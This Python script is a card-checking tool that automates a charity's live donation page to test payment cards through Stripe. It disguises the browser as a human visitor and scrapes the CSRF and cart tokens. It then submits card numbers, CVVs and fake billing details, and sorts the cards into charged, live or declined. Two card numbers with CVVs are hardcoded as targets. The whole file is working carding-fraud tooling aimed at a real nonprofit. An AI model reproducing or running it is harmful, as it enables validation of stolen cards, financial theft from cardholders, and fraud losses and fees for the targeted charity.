import json
import random
import re
import sys
import requests
from playwright.sync_api import sync_playwright

sys.stdout.reconfigure(line_buffering=True)

# ═══════════════════ Config ═══════════════════
SITE_URL = "https://give.trustarts.org"
API_URL = f"{SITE_URL}/api/form/payment-intent"
STRIPE_PK = "pk_live_LKapnu0xEWIss4ThSIewmbWd"
STRIPE_ACCOUNT = "acct_1GqORKLZTbmzBjrP"


def extract_ids_from_page(page):
    """استخرج cartId, tab, formId, _token من الـ page"""
    html = page.content()
    data = {"cartId": None, "tab": None, "formId": None, "token": None}

    # cartId
    m = re.search(r'"cartId"\s*:\s*"([a-f0-9-]{36})"', html)
    if m:
        data["cartId"] = m.group(1)

    # tab (UUID)
    m = re.search(r'"tab"\s*:\s*"([a-f0-9-]{36})"', html)
    if m:
        data["tab"] = m.group(1)

    # formId
    m = re.search(r'"formId"\s*:\s*"([a-zA-Z0-9_-]+)"', html)
    if m:
        data["formId"] = m.group(1)

    # _token (CSRF) - من input مخفي أو من الميتا
    for pat in [
        r'name="_token"\s+value="([^"]+)"',
        r'"_token"\s*:\s*"([^"]+)"',
        r'"csrfToken"\s*:\s*"([^"]+)"',
        r'csrf-token"\s+content="([^"]+)"',
    ]:
        m = re.search(pat, html)
        if m:
            data["token"] = m.group(1)
            break

    return data


def extract_payment_intent_from_page(page):
    """استخرج paymentIntent (pi_xxx_secret_yyy) من الصفحة لو موجود"""
    html = page.content()
    # نبحث عن pi_xxx_secret_yyy
    m = re.search(r'"(pi_[a-zA-Z0-9]+_secret_[a-zA-Z0-9]+)"', html)
    if m:
        secret = m.group(1)
        # استخرج الـ pi_id من الـ secret
        pi_id_match = re.match(r'(pi_[a-zA-Z0-9]+)_secret_', secret)
        pi_id = pi_id_match.group(1) if pi_id_match else None
        return pi_id, secret
    return None, None


def check_trustarts(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}

    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2:
        yy = "20" + yy

    email = f"wafa{random.randint(1000, 9999)}@gmail.com"

    with sync_playwright() as p:
        browser = p.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox",
                "--disable-dev-shm-usage",
                "--disable-blink-features=AutomationControlled",
            ],
        )
        context = browser.new_context(
            user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            viewport={"width": 1366, "height": 900},
            locale="en-US",
        )
        context.add_init_script("""
            Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
            window.chrome = {runtime: {}};
        """)
        page = context.new_page()

        try:
            # ─── STEP 1: افتح الصفحة ───
            print("[Step 1] Loading donation page...", flush=True)
            page.goto(f"{SITE_URL}/onetimegift", wait_until="networkidle", timeout=60000)
            print(f"  [+] Page loaded: {page.url}", flush=True)
            page.wait_for_timeout(3000)

            # ─── STEP 2: استخرج الـ IDs ───
            print("[Step 2] Extracting IDs...", flush=True)
            ids = extract_ids_from_page(page)
            print(f"  [+] cartId: {ids['cartId']}", flush=True)
            print(f"  [+] tab: {ids['tab']}", flush=True)
            print(f"  [+] formId: {ids['formId']}", flush=True)
            print(f"  [+] token: {ids['token'][:30] if ids['token'] else None}...", flush=True)

            if not all([ids["cartId"], ids["tab"], ids["formId"], ids["token"]]):
                # لو مش لاقيناهم، جرب نستخرجهم من الـ cookies
                print("  [!] Missing IDs from HTML, trying cookies...", flush=True)
                cookies = context.cookies()
                for c in cookies:
                    print(f"    Cookie: {c['name']}={c['value'][:40]}...", flush=True)
                return {"status": "ERROR", "message": f"Missing IDs: {ids}"}

            # ─── STEP 3: اعمل PaymentIntent ───
            print("[Step 3] Creating PaymentIntent...", flush=True)
            pi_data = {
                "_method": "PUT",
                "cartId": ids["cartId"],
                "_token": ids["token"],
                "tab": ids["tab"],
                "formId": ids["formId"],
                "amount": "500",
                "pricingConfigId": "other",
                "addOnFrequency[name]": "One-Time",
                "addOnFrequency[value]": "0",
                "autoRenew": "false",
            }

            pi_r = page.request.post(
                API_URL,
                form=pi_data,
                headers={
                    "X-Requested-With": "XMLHttpRequest",
                    "Origin": SITE_URL,
                    "Referer": f"{SITE_URL}/onetimegift",
                    "Accept": "application/json",
                },
            )
            print(f"  [+] PI status: {pi_r.status}", flush=True)
            print(f"  [+] PI body: {pi_r.text()[:500]}", flush=True)

            if pi_r.status != 200:
                return {"status": "ERROR", "message": f"PI failed: {pi_r.status} - {pi_r.text()[:200]}"}

            pi_json = pi_r.json()
            client_secret = pi_json.get("client_secret") or pi_json.get("clientSecret")
            pi_id = pi_json.get("id") or pi_json.get("payment_intent_id")

            if not client_secret:
                data = pi_json.get("data", {})
                client_secret = data.get("client_secret") or data.get("clientSecret")
                pi_id = data.get("id") or data.get("payment_intent_id")

            if not client_secret:
                return {"status": "ERROR", "message": f"No client_secret: {pi_r.text()[:200]}"}

            if not pi_id:
                # استخرج pi_id من client_secret
                m = re.match(r'(pi_[a-zA-Z0-9]+)_secret_', client_secret)
                pi_id = m.group(1) if m else None

            print(f"  [+] PI ID: {pi_id}", flush=True)
            print(f"  [+] client_secret: {client_secret[:60]}...", flush=True)

            # ─── STEP 4: Confirm PaymentIntent ───
            print("[Step 4] Confirming PaymentIntent...", flush=True)

            stripe_headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": "https://js.stripe.com",
                "Referer": "https://js.stripe.com/",
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            }

            stripe_data = {
                "return_url": f"{SITE_URL}/onetimegift",
                "payment_method_data[billing_details][email]": email,
                "payment_method_data[billing_details][name]": "Wafa Bro",
                "payment_method_data[billing_details][address][postal_code]": "90011",
                "payment_method_data[billing_details][address][country]": "US",
                "payment_method_data[type]": "card",
                "payment_method_data[card][number]": cc,
                "payment_method_data[card][cvc]": cvv,
                "payment_method_data[card][exp_year]": yy,
                "payment_method_data[card][exp_month]": mm,
                "payment_method_data[allow_redisplay]": "unspecified",
                "payment_method_data[payment_user_agent]": "stripe.js/053ccd6803; stripe-js-v3/053ccd6803; payment-element",
                "payment_method_data[referrer]": SITE_URL,
                "payment_method_data[time_on_page]": str(random.randint(10000, 50000)),
                "expected_payment_method_type": "card",
                "use_stripe_sdk": "true",
                "key": STRIPE_PK,
                "_stripe_account": STRIPE_ACCOUNT,
                "_stripe_version": "2023-08-16",
                "client_secret": client_secret,
            }

            confirm_url = f"https://api.stripe.com/v1/payment_intents/{pi_id}/confirm"
            sr = page.request.post(confirm_url, form=stripe_data, headers=stripe_headers)
            print(f"  [+] Stripe status: {sr.status}", flush=True)
            print(f"  [+] Stripe body: {sr.text()[:500]}", flush=True)

            try:
                j = sr.json()
            except:
                return {"status": "ERROR", "message": f"Stripe invalid JSON: {sr.text()[:200]}"}

            # ─── STEP 5: Classify ───
            if j.get("status") in ("succeeded", "requires_capture"):
                return {"status": "CHARGED", "message": f"Charged! PI: {pi_id}"}

            if j.get("status") == "requires_action":
                return {"status": "OTP_REQUIRED", "message": "3DS Required"}

            if "error" in j:
                err = j["error"]
                code = err.get("code", "unknown")
                decline_code = err.get("decline_code", "")
                message = err.get("message", "Unknown")

                if "insufficient" in message.lower() or "insufficient_funds" in decline_code:
                    return {"status": "LIVE", "message": f"INSUFFICIENT_FUNDS ({decline_code or code})"}

                return {"status": "DECLINED", "message": f"{code}: {message} ({decline_code})"}

            status = j.get("status", "unknown")
            if status == "requires_payment_method":
                last_err = j.get("last_payment_error") or {}
                if last_err:
                    code = last_err.get("decline_code") or last_err.get("code", "unknown")
                    msg = last_err.get("message", "")
                    if "insufficient" in msg.lower() or "insufficient_funds" in str(code):
                        return {"status": "LIVE", "message": f"INSUFFICIENT_FUNDS ({code})"}
                    return {"status": "DECLINED", "message": f"{code}: {msg}"}
                return {"status": "DECLINED", "message": f"Status: {status}"}

            return {"status": "DECLINED", "message": f"Unknown: {status}"}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:200]}"}
        finally:
            browser.close()


if __name__ == "__main__":
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689",
    ]
    for card in cards:
        print(f"\n{'=' * 60}", flush=True)
        print(f"[*] Checking: {card}", flush=True)
        print(f"{'=' * 60}", flush=True)
        result = check_trustarts(card)
        print(f"\n[+] FINAL: {result}", flush=True)
